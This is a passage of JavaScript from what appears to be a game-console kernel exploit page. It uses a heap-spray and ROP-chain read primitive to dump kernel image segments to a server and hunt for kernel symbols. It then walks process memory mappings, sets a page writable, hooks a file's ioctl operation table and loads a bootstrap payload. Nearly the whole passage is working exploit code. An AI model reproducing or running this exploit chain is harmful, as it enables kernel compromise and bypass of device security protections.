        }
      }
    } else {
      say("leak-only window  none (base carried over from this boot)");
    }

    if (grid) {
      say("leak-only base    " + text(kbase) + "  (16 KiB grid aligned)");
      const KNOWN = KNOWN_LAYOUT[FW_KEY];
      if (KNOWN) {
        /* One shot for the whole segment, header included. The first grab
           proves the base is the image start; the rest are the bytes. Two
           takes for the entire run -- base, then this -- instead of four.
           Everything it needs is local: the helpers further down live inside
           the header-read branch, which this path never enters. */
        const wantSeg = (ctx.params && ctx.params.get("seg")) || "text";
        const doDump = !!(ctx.params && ctx.params.get("dump") === "1");
        /* ?chunk= is written by hand on a console browser, and a hand writes
           0x10000. Base ten parsing reads that as zero and the size silently
           falls back to the default, which looks exactly like the option
           being ignored -- because it was. */
        const numArg = function (s, dflt) {
          if (!s) return dflt;
          const x = /^0x/i.test(s) ? parseInt(s, 16) : parseInt(s, 10);
          return isFinite(x) ? x : dflt;
        };
        const chunkWant2 = numArg((ctx.params && ctx.params.get("chunk")) || "", 0);
        const postSeg = function (tag, rva, u8, n) {
          if (!doDump) return 0;
          try {
            const x = new XMLHttpRequest();
            x.open("POST", "/api/dump?seg=" + tag + "&rva=0x" + (rva >>> 0).toString(16), false);
            x.setRequestHeader("Content-Type", "application/octet-stream");
            x.send(u8.slice(0, n));
            if (x.status >= 200 && x.status < 300) return n;
            say("leak-only post    " + tag + " +0x" + (rva >>> 0).toString(16)
                + " refused with " + x.status);
          } catch (e) {
            say("leak-only post    " + tag + " +0x" + (rva >>> 0).toString(16)
                + " failed: " + (e && e.message ? e.message : String(e)));
          }
          return 0;
        };
        let seg = null;
        for (let i = 0; i < KNOWN.length; i++)
          if (KNOWN[i].tag === wantSeg) seg = KNOWN[i];
        if (!seg) {
          say("leak-only layout  no " + wantSeg + " segment in the known layout");
          STATE.retry = true;
        } else if (!doDump) {
          /* Base-only run: the whole point is to spend no take, so the chain
             is never built. The next load hands the base back in and dumps. */
          say("leak-only seg     " + seg.tag + " rva=0x" + seg.rva.toString(16)
              + " len=0x" + seg.len.toString(16) + " -- dump off, no take spent");
        } else {
          /* A slice can be asked for by RVA. A dump that dies halfway leaves
             the bytes before the cut already on the disk, and re-reading them
             spends a boot on a question it has already answered. */
          dumpAttempted = true;
          const skipArg = parseInt((ctx.params && ctx.params.get("skip")) || "", 16) || 0;
          const lenArg = parseInt((ctx.params && ctx.params.get("len")) || "", 16) || 0;
          const from = (skipArg > 0 && skipArg < seg.len) ? skipArg : 0;
          const span = (lenArg > 0 && from + lenArg < seg.len) ? lenArg : seg.len - from;
          say("leak-only SEG     " + seg.tag + " rva=0x" + seg.rva.toString(16)
              + " len=0x" + seg.len.toString(16) + "  (known layout, no header shot)");
          if (from || span !== seg.len)
            say("leak-only slice   +0x" + from.toString(16) + " .. +0x"
                + (from + span).toString(16) + "  (" + (span / 1048576).toFixed(2)
                + " MiB of " + (seg.len / 1048576).toFixed(2) + ")");
          const CH2 = (chunkWant2 >= 0x1000 && chunkWant2 <= 0x400000)
            ? chunkWant2 : 0x100000;
          const nch = Math.max(1, Math.ceil(span / CH2));
          const room = Math.max(0x1000, (nch + 3) * 0x90 + 0x400);
          const out = alloc(span + 16);
          wipe(out, span + 16);
          const hb = alloc(0x410);
          wipe(hb, 0x410);
          /* A pointer per grab, in a table. A single source pointer makes
             every grab copy the same megabyte: the chain loads rax once and
             nothing in it ever advances the address, so thirteen grabs of the
             first megabyte land in thirteen different places. The header is
             still read from the image start, because a slice begins
             mid-instruction and would never carry the magic. */
          const src = alloc(8 * nch + 16);
          for (let i = 0; i < nch; i++)
            pokeAt(src, i * 8, plus(kbase, seg.rva + from + i * CH2));
          const hsrc = alloc(16);
          pokeAt(hsrc, 0, kbase);
          /* The destination is one buffer the size of the slice. If the
             exploit cannot name its address -- a large ArrayBuffer may be
             allocated somewhere the address walk does not describe -- every
             grab writes to the wrong place and the kernel faults with nothing
             on the log to say why. The userland primitive can check it for
             free, so check it. */
          let bufOk = true;
          for (let i = 0; i < 4; i++) {
            const off = Math.floor((span - 8) * i / 3);
            pokeAt(out, off, v(0x5a5a0000 + i * 0x101, 0xdeadbeef));
            const got = rd8(plus(out.at, off));
            if (got.low !== ((0x5a5a0000 + i * 0x101) >>> 0) || got.hi !== 0xdeadbeef)
              bufOk = false;
          }
          say("leak-only check   destination " + text(out.at) + "  "
              + (span / 1048576).toFixed(2) + " MiB round-trip "
              + (bufOk ? "ok" : "FAILED -- not firing the chain"));
          if (!bufOk) {
            STATE.retry = false;
            return false;
          }
          say("leak-only shot    " + seg.tag + " header + " + nch
              + " grabs, one chain, room 0x" + room.toString(16));
          let r = null;
          try {
            r = shot.take(function (c) {
              c.load_rax(hsrc.at);
              c.grab(hb.at, 0x400);
              c.load_rax(src.at);
              for (let i = 0; i < nch; i++) {
                const o = i * CH2;
                c.grab(plus(out.at, o), Math.min(CH2, span - o));
                if (i + 1 < nch) c.load_rax(plus(src.at, (i + 1) * 8));
              }
            }, room);
          } catch (e) {
            say("leak-only shot    threw: " + (e && e.message ? e.message : String(e)));
          }
          if (!ran(r)) {
            say("leak-only shot    " + seg.tag + " " + (r === null
                ? ("null -- " + (shot.why || "no reason recorded"))
                : ("returned " + r)) + ", sprayed " + shot.sprayed);
            STATE.retry = true;
          } else {
            const magic = hb.dv.getUint32(0, true) >>> 0;
            say("leak-only head    magic 0x" + magic.toString(16)
                + (magic === 0x464c457f ? "  ELF confirmed" : "  NOT ELF"));
            if (magic !== 0x464c457f) {
              say("leak-only layout  base does not point at the image -- not dumping");
              STATE.retry = true;
            } else {
              let got = 0, holes = 0;
              for (let i = 0; i < nch; i++) {
                const o = i * CH2;
                const n = Math.min(CH2, span - o);
                let any = false;
                for (let k = 0; k < n; k += 16) {
                  if (out.u8[k] || out.u8[k + 1] || out.u8[k + 2]) { any = true; break; }
                }
                if (!any) {
                  holes++;
                  say("leak-only hole    +0x" + ((seg.rva + from + o) >>> 0).toString(16));
                  continue;
                }
                if (postSeg(seg.tag, (seg.rva + from + o) >>> 0, out.u8.subarray(o), n) === n)
                  got += n;
                else
                  holes++;
              }
              sliceWrote = got;
              if (holes) say("leak-only shot    " + holes + " of " + nch
                             + " grabs did not land on the disk");
              if (nch > 1) {
                let diff = 0;
                const a0 = (nch - 1) * CH2;
                for (let k = 0; k < 32; k++)
                  if (out.u8[k] !== out.u8[a0 + k]) { diff = 1; break; }
                if (!diff) say("leak-only WARN    the last grab matches the first"
                               + " -- the source did not advance");
              }
              say("leak-only seg     " + seg.tag + " +0x" + from.toString(16)
                  + " " + (got / 1048576).toFixed(2) + " MiB written in one shot");
              if (holes) STATE.retry = true;
            }
          }
        }
      } else {
      let head = null, headTries = 0, hdrBuf = null;
      const HB = 0x400;
      /* One shot reads the ELF header AND the program header table. e_phoff
         lives at 0x20 and the table follows at 0x40, so 0x400 bytes answers
         every question the image can be asked about its own layout. The old
         code spent six shots here retrying a sixty-four byte read, and the
         console only grants about five shots in total -- the dump never got
         to run because the header kept eating the budget. */
      {
        headTries = 1;
        try {
          const hb = alloc(HB + 16);
          wipe(hb, HB + 16);
          const headAt = alloc(16);
          pokeAt(headAt, 0, kbase);
          say("leak-only head    reading " + HB + " bytes at the base");
          const rHead = shot.take(function (c) {
            c.load_rax(headAt.at);
            c.grab(hb.at, HB);
          });
          if (ran(rHead)) {
            const w = [];
            let any = false;
            for (let i = 0; i < 16; i++) {
              const x = hb.dv.getUint32(i * 4, true) >>> 0;
              w.push(x);
              if (x) any = true;
            }
            if (any) { head = w; hdrBuf = hb; }
            else say("leak-only shot    ran, but the buffer stayed empty");
          } else {
            say("leak-only shot    " + (rHead === null
                ? ("null -- " + (shot.why || "no reason recorded"))
                : ("returned " + rHead)) + ", sprayed " + shot.sprayed);
          }
        } catch (e) {
          say("leak-only shot error: " + (e && e.message ? e.message : String(e)));
        }
      }
      if (head && head.length === 16) {
        const ascii = [];
        for (let i = 0; i < 16; i++) {
          const b = (head[i >> 2] >>> ((i & 3) * 8)) & 0xff;
          ascii.push(b >= 0x20 && b < 0x7f ? String.fromCharCode(b) : ".");
        }
        const kernely = head.some(function (w) { return (w >>> 0) === 0xffffffff; })
          || head.some(function (w) { return w >= 0x80000000; })
          || head[0] === 0x464c457f;
        say("leak-only head    " + head.map(function (w) {
          return ("0000000" + w.toString(16)).slice(-8);
        }).join(" ") + "  [" + headTries + " try]");
        say("leak-only ascii   " + ascii.join(""));
        postLogNow();
        if (head[0] === 0x464c457f) {
          say("leak-only ELF     confirmed -- 7f 45 4c 46 at the base");
          /* With a confirmed base and a working read, the image can be asked
             for its own symbols. That is the only honest way to learn 14.02's
             patch sites: the 14.00 RVAs are wrong for this firmware, and a
             kernel image is not available to diff against. */
          try {
            const kread = function (addr, len) {
              /* Every read is a full shot -- a free, a spray, a chain -- and a
                 shot is not always granted. Returning a wiped buffer on a
                 refused shot is how e_shoff came back as zero and the image
                 was declared symbol-stripped. Retry, and fail loudly. */
              for (let attempt = 0; attempt < 3; attempt++) {
                const buf = alloc(len + 16);
                wipe(buf, len + 16);
                const at = alloc(16);
                pokeAt(at, 0, addr);
                let ok = false;
                try {
                  const r = shot.take(function (c) {
                    c.load_rax(at.at);
                    c.grab(buf.at, len);
                  });
                  ok = ran(r);
                } catch (e) { ok = false; }
                if (ok) {
                  let any = false;
                  for (let i = 0; i + 4 <= len && !any; i += 4)
                    if (buf.dv.getUint32(i, true)) any = true;
                  if (any) return buf;
                }
              }
              throw new Error("kread refused at " + hex32(addr.low >>> 0)
                              + " len " + len + " -- "
                              + (shot.why || "no reason recorded")
                              + " | fired " + shot.fired
                              + " sprayed " + shot.sprayed);
            };
            const q64 = function (d, o) {
              return { lo: d.getUint32(o, true) >>> 0, hi: d.getUint32(o + 4, true) >>> 0 };
            };
            const hdr = hdrBuf;
            if (!hdr) throw new Error("no header buffer");
            const shoff = q64(hdr.dv, 0x28);
            const shentsize = hdr.dv.getUint16(0x3a, true) || 64;
            const shnum = hdr.dv.getUint16(0x3c, true);
            const shstrndx = hdr.dv.getUint16(0x3e, true);
            const phoff = q64(hdr.dv, 0x20);
            const phentsize = hdr.dv.getUint16(0x36, true);
            const phnum = hdr.dv.getUint16(0x38, true);
            say("leak-only ELF     shoff=0x" + shoff.lo.toString(16)
                + " shnum=" + shnum + " ent=" + shentsize
                + " shstrndx=" + shstrndx);
            say("leak-only ELF     phoff=0x" + phoff.lo.toString(16)
                + " phnum=" + phnum + " phent=" + phentsize);

            /* A section table is optional. A program table is not: without it
               nothing in the file says where anything is loaded. The kernel is
               built without section headers (e_shoff = e_shnum = 0), so the
               sections were a dead end from the first byte -- but the loadable
               segments are still described, and they are what a scan needs. */
            const segs = [];
            if (phoff.lo && phnum >= 1 && phnum <= 32
                && phentsize >= 32 && phentsize <= 128) {
              /* The table is already in the header buffer when it fits --
                 reading it again would be a second shot for bytes this page
                 is holding. */
              const phLen = Math.min(phnum * phentsize, 0x1000);
              const inHdr = hdrBuf && phoff.lo + phLen <= hdrBuf.ab.byteLength;
              const ph = inHdr ? null : kread(plus(kbase, phoff.lo), phLen);
              const phAt = function (o) {
                return inHdr ? (hdrBuf.dv.getUint32(phoff.lo + o, true) >>> 0)
                             : (ph.dv.getUint32(o, true) >>> 0);
              };
              const q64p = function (o) {
                return { lo: phAt(o), hi: phAt(o + 4) };
              };
              if (inHdr) say("leak-only SEG     table came with the header, no second read");
              for (let i = 0; i < phnum; i++) {
                const o = i * phentsize;
                const type = phAt(o);
                const flags = phAt(o + 4);
                const off = q64p(o + 8);
                const vaddr = q64p(o + 0x10);
                const filesz = q64p(o + 0x20);
                const memsz = q64p(o + 0x28);
                say("leak-only SEG     t=" + type + " f=" + flags
                    + " off=0x" + off.lo.toString(16)
                    + " va=0x" + vaddr.lo.toString(16)
                    + " fsz=0x" + filesz.lo.toString(16)
                    + " msz=0x" + memsz.lo.toString(16));
                if (type === 1 && filesz.lo
                    && (vaddr.lo >>> 0) >= (kbase.low >>> 0))
                  segs.push({ rva: ((vaddr.lo >>> 0) - (kbase.low >>> 0)) >>> 0,
                              len: filesz.lo, flags: flags });
              }
            } else {
              say("leak-only ELF     no program table either -- nothing to walk");
            }

            /* The kernel keeps an export table for loadable modules. If that
               table is in the image, the names it exports are in the image as
               plain C strings, and a string is enough to find the entry that
               points at the function. Scan every file-backed byte the segments
               describe and report where each wanted name sits. */
            const WANT = ["bcopy", "bzero", "memcpy", "pagezero", "pagecopy",
                          "copyin", "copyinstr", "copystr", "dlsym", "load_prx",
                          "prison0", "rootvnode", "kernbase", "kernel_pmap"];
            const hits = {};
            for (let w = 0; w < WANT.length; w++) hits[WANT[w]] = [];
            /* A kernel image is not one flat mapping. The segments sit where
               the linker put them, and a read that steps outside a mapped page
               takes the console down -- which is what an eight megabyte grab
               did. Start small, prove the range, grow only after a read comes
               back whole, and post the log before each one so the last line on
               the server names the read that killed it. */
            let CH = 0x10000;
            const chunkArg = (ctx.params && ctx.params.get("chunk")) || "";
            const chunkWant = chunkArg
              ? (/^0x/i.test(chunkArg) ? parseInt(chunkArg, 16) : parseInt(chunkArg, 10))
              : 0;
            if (chunkWant >= 0x1000 && chunkWant <= 0x100000) CH = chunkWant;
            /* 1 MiB is the proven ceiling. A 2 MiB grab was refused on every
               retry at two unrelated addresses, so it is the size that fails
               and not the range. */
            const MAXCH = 0x100000;
            const scanOn = !(ctx.params && ctx.params.get("scan") === "0");
            const dumpOn = !!(ctx.params && ctx.params.get("dump") === "1");
            const postLog = function () { flushLog(true); };
            /* The bytes, to a file. A kernel image cannot be obtained any
               other way on this firmware -- the PUP payload is encrypted and
               no 14.02 image exists -- so a working read is the only copy of
               the real machine code that will ever exist, and it has to be on
               a disk before the console reboots. */
            const postBytes = function (tag, rva, u8, n) {
              if (!dumpOn) return;
              /* Synchronous for the same reason the log is: the next shot can
                 take the console, and a megabyte still in an async queue is a
                 megabyte that never reaches the disk. */
              try {
                const x = new XMLHttpRequest();
                x.open("POST", "dump?seg=" + tag + "&rva=0x"
                       + (rva >>> 0).toString(16), false);
                x.setRequestHeader("Content-Type", "application/octet-stream");
                x.send(u8.slice(0, n));
              } catch (e) {
                say("leak-only post    " + tag + " +0x" + (rva >>> 0).toString(16)
                    + " failed: " + (e && e.message ? e.message : String(e)));
              }
            };

            /* The version string is the one landmark that is guaranteed to be
               in the image. Names are optional on a stripped kernel and every
               name search can come back empty and prove nothing; the firmware
               string cannot. */
            const VNEEDLE = "14.02-HCX";

            /* Writable first: an export table lives in .data, and .data is the
               segment least likely to share pages with anything already read. */
            segs.sort(function (x, y) { return (y.flags & 2) - (x.flags & 2); });

            let scanned = 0, shots = 0, chunks = 0, vhits = 0;
            let lastOk = 0, stopped = false, targetEnd = 0;
            /* 1 MiB per memcpy is the size the primitive has already
               proven. ?chunk= overrides it: a bigger grab is a shorter
               chain, a smaller one is a longer chain, and which of the
               two the console prefers is a measurement, not an opinion. */
            const CHUNK = (chunkWant >= 0x1000 && chunkWant <= 0x400000)
              ? chunkWant : 0x100000;
            const segArg = (ctx.params && ctx.params.get("seg")) || "";
            /* One shot per segment, not one per megabyte. Every shot is a
               free, a spray and a kqueue that ends up pointing at memory the
               kernel already gave away; the console grants about five before
               it faults. A dump needs four: base, header, text, data. So the
               whole segment rides a single chain -- one memcpy gadget call
               per CHUNK, thirteen calls for the text, one shot. */
            const dumpOne = function (seg, segTag) {
              const nch = Math.max(1, Math.ceil(seg.len / CHUNK));
              const room = Math.max(0x1000, nch * 0x90 + 0x400);
              const out = alloc(seg.len + 16);
              wipe(out, seg.len + 16);
              const src = alloc(16);
              pokeAt(src, 0, plus(kbase, seg.rva));
              say("leak-only shot    " + segTag + " " + nch
                  + " grabs in one chain, room 0x" + room.toString(16));
              let r = null;
              try {
                r = shot.take(function (c) {
                  c.load_rax(src.at);
                  for (let i = 0; i < nch; i++) {
                    const o = i * CHUNK;
                    c.grab(plus(out.at, o), Math.min(CHUNK, seg.len - o));
                    if (i + 1 < nch) c.load_rax(src.at);
                  }
                }, room);
              } catch (e) {
                say("leak-only shot    " + segTag + " threw: "
                    + (e && e.message ? e.message : String(e)));
                return null;
              }
              if (!ran(r)) {
                say("leak-only shot    " + segTag + " " + (r === null
                    ? ("null -- " + (shot.why || "no reason recorded"))
                    : ("returned " + r)) + ", sprayed " + shot.sprayed);
                return null;
              }
              shots++;
              let got = 0, holes = 0;
              for (let i = 0; i < nch; i++) {
                const o = i * CHUNK;
                const n = Math.min(CHUNK, seg.len - o);
                let any = false;
                for (let k = 0; k < n; k += 16) {
                  if (out.u8[k] || out.u8[k + 1] || out.u8[k + 2]) { any = true; break; }
                }
                if (!any) {
                  holes++;
                  say("leak-only hole    +0x" + ((seg.rva + o) >>> 0).toString(16));
                  continue;
                }
                postBytes(segTag, (seg.rva + o) >>> 0, out.u8.subarray(o), n);
                got += n;
                chunks++;
                lastOk = seg.rva + o + n;
              }
              if (holes) say("leak-only shot    " + segTag + " " + holes
                             + " of " + nch + " grabs came back empty");
              return got;
            };

            for (let si = 0; si < segs.length && scanOn; si++) {
              const seg = segs[si];
              const segTag = (seg.flags & 2) ? "data" : "text";
              if (segArg && segArg !== segTag) continue;
              if (seg.rva + seg.len > targetEnd) targetEnd = seg.rva + seg.len;
              say("leak-only seg     " + segTag + " rva=0x" + seg.rva.toString(16)
                  + " len=0x" + seg.len.toString(16));
              const got = dumpOne(seg, segTag);
              if (got) scanned += got;
              if (got === null) {
                stopped = true;
                say("leak-only seg     " + segTag + " failed -- nothing written");
              } else {
                say("leak-only seg     " + segTag + " "
                    + (got / 1048576).toFixed(2) + " MiB written");
              }
            }
            say("leak-only scan    " + (scanned / 1048576).toFixed(1)
                + " MiB in " + shots + " reads, " + vhits + " version hit(s)"
                + (dumpOn ? ", dumped" : ", not dumped"));

            /* A segment that came back empty is worth one more attempt, and
               only one: a reload re-derives the base, and a console that
               cannot read must not spin. */
            const autoOn = !!(ctx.params && ctx.params.get("auto") === "1");
            if (autoOn && scanOn && stopped) {
              say("leak-only auto    a segment failed, reloading once");
              const nextUrl = "jb16.html?log=1&afterglow=leak&dump=1&seg="
                + (segArg || "text") + "&auto=0&v=34";
              setTimeout(function () {
                try { location.replace(nextUrl); } catch (e) {}
              }, 5000);
            }
            let anyName = 0;
            for (let w = 0; w < WANT.length; w++) {
              const t = WANT[w];
              if (!hits[t].length) continue;
              anyName++;
              say("leak-only STR     " + t + "  " + hits[t].map(function (x) {
                return "+0x" + x.toString(16);
              }).join(" "));
            }
            say("leak-only STR     " + (anyName
                ? anyName + " of " + WANT.length + " names present"
                : "no exported symbol names in the image"));
            if (!segs.length)
              say("leak-only ELF     no loadable segments -- nothing scanned");

            if (shoff.lo && shnum >= 4 && shnum <= 96) {
            const shBytes = Math.min(shentsize * shnum, 0x4000);
            const shTab = kread(plus(kbase, shoff.lo), shBytes);
            const sec = function (i) {
              const o = i * shentsize;
              return {
                name: shTab.dv.getUint32(o, true) >>> 0,
                type: shTab.dv.getUint32(o + 4, true) >>> 0,
                addr: q64(shTab.dv, o + 0x10),
                off: q64(shTab.dv, o + 0x18),
                size: q64(shTab.dv, o + 0x20),
                link: shTab.dv.getUint32(o + 0x28, true) >>> 0,
                entsize: q64(shTab.dv, o + 0x38),
              };
            };

            /* section name table */
            const si = (shstrndx < shnum) ? sec(shstrndx) : null;
            let strTab = null;
            if (si) strTab = kread(plus(kbase, si.off.lo), Math.min(si.size.lo, 0x2000));
            const shName = function (off) {
              if (!strTab || off >= Math.min(si.size.lo, 0x2000)) return "?";
              let s = "";
              for (let i = off; i < Math.min(si.size.lo, 0x2000); i++) {
                const b = strTab.u8[i];
                if (!b) break;
                s += String.fromCharCode(b);
              }
              return s || "?";
            };

            let symtab = null, strtab = null;
            const names = [];
            for (let i = 1; i < shnum && i < 64; i++) {
              const s = sec(i);
              const nm = shName(s.name);
              if (nm === ".symtab") symtab = s;
              else if (nm === ".strtab") strtab = s;
              if (names.length < 12) names.push(nm);
            }
            say("leak-only ELF     sections " + names.join(" "));
            if (!symtab || !strtab) {
              say("leak-only ELF     no .symtab/.strtab -- symbols are stripped");
            } else {
              say("leak-only ELF     symtab off=" + hex32(symtab.off.lo)
                  + " size=" + hex32(symtab.size.lo)
                  + " strtab size=" + hex32(strtab.size.lo));

              /* read the string table, then find where each wanted name sits
                 in it -- a symbol's st_name is an index into exactly this */
              const strSize = Math.min(strtab.size.lo, 0x20000);
              const st = kread(plus(kbase, strtab.off.lo), strSize);
              const WANT = ["bcopy", "bzero", "memcpy", "pagezero", "pagecopy",
                            "copyin", "copyinstr", "copystr", "dlsym", "load_prx",
                            "prison0", "rootvnode", "kernbase", "kernel_pmap"];
              const idx = {};
              for (let w = 0; w < WANT.length; w++) {
                const t = WANT[w];
                for (let i = 0; i + t.length < strSize; i++) {
                  let ok = true;
                  for (let k = 0; k < t.length; k++) {
                    if (st.u8[i + k] !== t.charCodeAt(k)) { ok = false; break; }
                  }
                  if (!ok) continue;
                  if (i > 0 && st.u8[i - 1] !== 0) continue;   /* not a name start */
                  if (st.u8[i + t.length] !== 0) continue;      /* not a name end */
                  if (idx[t] === undefined) idx[t] = i;
                }
              }

              /* walk the symbol table in windows; each entry is 24 bytes and
                 st_name is the first word */
              const ents = symtab.entsize.lo || 24;
              const total = Math.floor(symtab.size.lo / ents);
              const CH = 0x2000;
              const per = Math.floor(CH / ents);
              const found = {};
              for (let base_i = 0; base_i < total && base_i < 512 * per; base_i += per) {
                const n = Math.min(per, total - base_i);
                const chunk = kread(plus(kbase, (symtab.off.lo + base_i * ents) >>> 0), n * ents);
                for (let i = 0; i < n; i++) {
                  const o = i * ents;
                  const sn = chunk.dv.getUint32(o, true) >>> 0;
                  for (let w = 0; w < WANT.length; w++) {
                    const t = WANT[w];
                    if (idx[t] !== undefined && idx[t] === sn && found[t] === undefined) {
                      const val = q64(chunk.dv, o + 8);
                      if (val.hi === kbase.hi) found[t] = (val.lo - kbase.lo) >>> 0;
                    }
                  }
                }
              }
              const lines = [];
              for (let w = 0; w < WANT.length; w++) {
                const t = WANT[w];
                if (found[t] !== undefined)
                  lines.push(t + "=0x" + found[t].toString(16));
              }
              say("leak-only SYMS    " + (lines.length ? lines.join(" ") : "none matched"));
            }
            }
          } catch (e) {
            say("leak-only ELF     threw: " + String((e && e.message) || e));
          }
        } else if (kernely) {
          say("leak-only prison0   no ELF at the base -- not the image start");
        }
      } else {
        say("leak-only head    unreadable after " + headTries + " tries");
        /* The base survives in STATE, so the next attempt skips the leak
           entirely and spends every shot it has on the header instead of
           splitting them between deriving and reading. Four attempts of six
           shots each is a far better bet than four shots once. The log is
           still posted -- a failed attempt is the only thing that says why. */
        STATE.retry = true;
      }
      }
    }
    if (dumpAttempted && !sliceWrote) say("leak-only nothing was written");

    /* Hand the log back to the server. The console's screen is 1080p and the
       interesting values are eight hex digits wide; a photograph of that is
       a guess. A POST is exact. Best effort -- a failure here changes nothing
       about the run. */
    flushLog(true);

    /* The walk. One slice per page load is one shot per page load, and a page
       load is the only thing that resets the console's shot budget. Advancing
       from inside the page means the whole segment drains without a finger on
       the screen -- and a run that wrote nothing stops instead of stepping
       over the hole it failed on. */
    const autoOn = !!(ctx.params && ctx.params.get("auto") === "1");
    if (autoOn && sliceWrote > 0 && !STATE.retry) {
      const segArg = (ctx.params && ctx.params.get("seg")) || "text";
      say("leak-only walk    next hole in 2 s");
      flushLog(true);
      setTimeout(function () {
        try { location.replace("next?seg=" + segArg + "&auto=1"); } catch (e) {}
      }, 2000);
    }

    return !STATE.retry;
  }

  const kat = function (rva) { return plus(kbase, rva); };

  /* ---- handles and mappings, in one chain ------------------------------ */

  let probe = -1, node = null;
  for (let i = 0; i < PROBE_NODES.length && probe < 0; i++) {
    probe = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (probe >= 0) node = PROBE_NODES[i];
  }
  if (probe < 0) { say("[2] no device node opened for the probe descriptor"); return false; }

  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(hostFree, off)) !== 0) {
      say("[2] the spare room behind libc is occupied -- nothing written");
      return false;
    }
  }
  say("[2] probe fd " + probe + " on " + node + ", " + (HOST.last - HOST.free)
      + " bytes of spare room behind libc");

  /* How far the kernel side has to be walked. The listing already told us
     where the host page sits; one entry of slack, and never more than the
     table we allocated for. */
  let reach = TUNE.entries;
  if (MAPS) {
    for (let i = 0; i < MAPS.length; i++) {
      const a0 = MAPS[i][0], b0 = MAPS[i][1];
      const above = a0.hi < hostPage.hi || (a0.hi === hostPage.hi && a0.low <= hostPage.low);
      const below = hostPage.hi < b0.hi || (hostPage.hi === b0.hi && hostPage.low < b0.low);
      if (above && below) { reach = Math.min(TUNE.entries, i + 2); break; }
    }
  }
  say("[3a] walking " + reach + " of " + TUNE.entries + " entries"
      + (MAPS ? (", " + MAPS.length + " mapped") : ""));

  const note = alloc(128), ftab = alloc(0x100);
  const maps = alloc(TUNE.entries * TUNE.stride + 0x100);
  wipe(note, 128); wipe(ftab, 0x100); wipe(maps, TUNE.entries * TUNE.stride);

  /* Four shots or three: the walk through the mapping list can ride along
     with the handle chain or cost a shot of its own. Separate is the form
     that has evidence behind it; merged is one shot fewer, and so one more
     chance of the hole being won by something else. */
  const merged = ((ctx.params && ctx.params.get("shots")) || "4") === "3";

  const walkLoop = function (c) {
    for (let k = 0; k < reach; k++) {
      const src = c.grab(plus(maps.at, k * TUNE.stride), TUNE.stride);
      c.load_rax(c.where(src));
      c.gad("load8");
    }
  };

  const r2 = shot.take(function (c) {
    c.slot(kat(K.swap_rbp));
    c.save_rax(note.at);
    c.slot(kat(K.swap_rbp));
    c.load_rax(note.at);
    c.follow(0);
    c.follow(-0x148);                 /* thread */
    c.save_rax(plus(note.at, 8));
    c.gad("load8");                   /* process */
    c.save_rax(plus(note.at, 16));
    c.follow(0x48);                   /* descriptor table */
    c.follow(0);                      /* open file array */
    c.follow(probe * 8);              /* our file */
    c.save_rax(plus(note.at, 40));
    c.gad("load8");                   /* its operation table */
    c.save_rax(plus(note.at, 48));
    c.grab(ftab.at, 0x58);

    if (merged) {
      c.load_rax(plus(note.at, 16));  /* process again, memcpy clobbered rax */
      c.follow(0x168);                /* address space */
      c.gad("load8");                 /* first mapping */
      walkLoop(c);
    }
  }, merged ? 0x1000 + reach * 0x100 : 0x1000);

  const file = qAt(note, 40), ops = qAt(note, 48);
  say("[3] chain=" + (r2 === null ? ("null -- " + shot.why) : r2) + " file=" + text(file) + " ops=" + text(ops));
  if (!inHeap(file) || !inText(ops)) {
    say("    handles implausible -- nothing written"); STATE.retry = true; return false;
  }

  let sane = 0;
  for (let k = 0; k < 10; k++) if (inText(qAt(ftab, k * 8))) sane++;
  if (sane < 6) { say("    operation table unusable, " + sane + " of 10"); return false; }

  let r2b = -1;
  if (!merged) {
    r2b = shot.take(function (c) {
      c.slot(kat(K.swap_rbp));
      c.save_rax(note.at);
      c.slot(kat(K.swap_rbp));
      c.load_rax(note.at);
      c.follow(0);
      c.follow(-0x148);               /* thread */
      c.gad("load8");                 /* process */
      c.follow(0x168);                /* address space */
      c.gad("load8");                 /* first mapping */
      walkLoop(c);
    }, 0x1000 + reach * 0x100);
    say("[3b] address space walked, chain="
        + (r2b === null ? ("null -- " + shot.why) : r2b));
    if (!ran(r2b)) {
      say("    the chain did not run -- the hole was refilled with a real object");
      STATE.retry = true;
      return false;
    }
  }

  /* ---- the mapping that covers the host page --------------------------- */

  let hit = null, walked = 0;
  for (let k = 0; k < reach; k++) {
    const from = qAt(maps, k * TUNE.stride + 0x20);
    const upto = qAt(maps, k * TUNE.stride + 0x28);
    if (from.low === 0 && from.hi === 0 && upto.low === 0 && upto.hi === 0) break;
    /* the list is circular and its head spans the whole address space, so it
       matches everything. Anything wider than a terabyte is that head. */
    if (upto.hi - from.hi > 0x100) break;
    walked = k + 1;
    const above = from.hi < hostPage.hi || (from.hi === hostPage.hi && from.low <= hostPage.low);
    const below = hostPage.hi < upto.hi || (hostPage.hi === upto.hi && hostPage.low < upto.low);
    if (above && below) { hit = k; break; }
  }
  if (hit === null) { say("[4] no mapping covers the host page, " + walked + " walked"); return false; }
  /* the address of entry k is the forward pointer of entry k-1, so the first
     entry has nothing to take it from */
  if (hit === 0) { say("[4] the host page is the first mapping -- cannot address it"); return false; }

  const rights = maps.dv.getUint32(hit * TUNE.stride + 0x5c, true);
  const locked = maps.dv.getUint32(hit * TUNE.stride + 0x88, true);
  const here = qAt(maps, (hit - 1) * TUNE.stride + 0x08);
  const now = rights % 256, ceiling = Math.floor(rights / 256) % 256;

  say("[4] mapping " + hit + " at " + text(here) + " rights=0x" + now.toString(16)
      + " ceiling=0x" + ceiling.toString(16));
  if (locked % 2 === 1 || !inHeap(here) || now === 0 || ceiling === 0
      || Math.floor(now / 4) % 2 !== 1) {
    say("    not the mapping we want -- nothing written"); return false;
  }

  /* ---- widen it, take over the file, run the bootstrap ----------------- */

  /* the page already reads and executes; all it lacks is write. Touching the
     execute bit here is what broke every earlier attempt. */
  let widened = rights;
  if (Math.floor(widened / 0x200) % 2 === 0) widened += 0x200;

  const wRights = alloc(16); wRights.dv.setUint32(0, widened >>> 0, true);
  const wTable = alloc(16); pokeAt(wTable, 0, ftab.at);
  pokeAt(ftab, 0x18, hostFree);                      /* the ioctl slot */

  const r3 = shot.take(function (c) {
    c.put(plus(here, 0x5c), wRights.at, 4);
    c.put(plus(file, 0x08), wTable.at, 8);
  });
  say("[5] widen and hook: " + (r3 === null ? ("null -- " + shot.why) : r3));
  if (!ran(r3)) { say("    chain did not run -- kernel untouched"); STATE.retry = true; return false; }

  if (sc(S.mprotect, hostPage, 0x1000, 7).i32 !== 0) {
    say("    page did not turn writable -- not calling into it"); return false;
  }
  const boot = unhex(BOOTSTRAP);
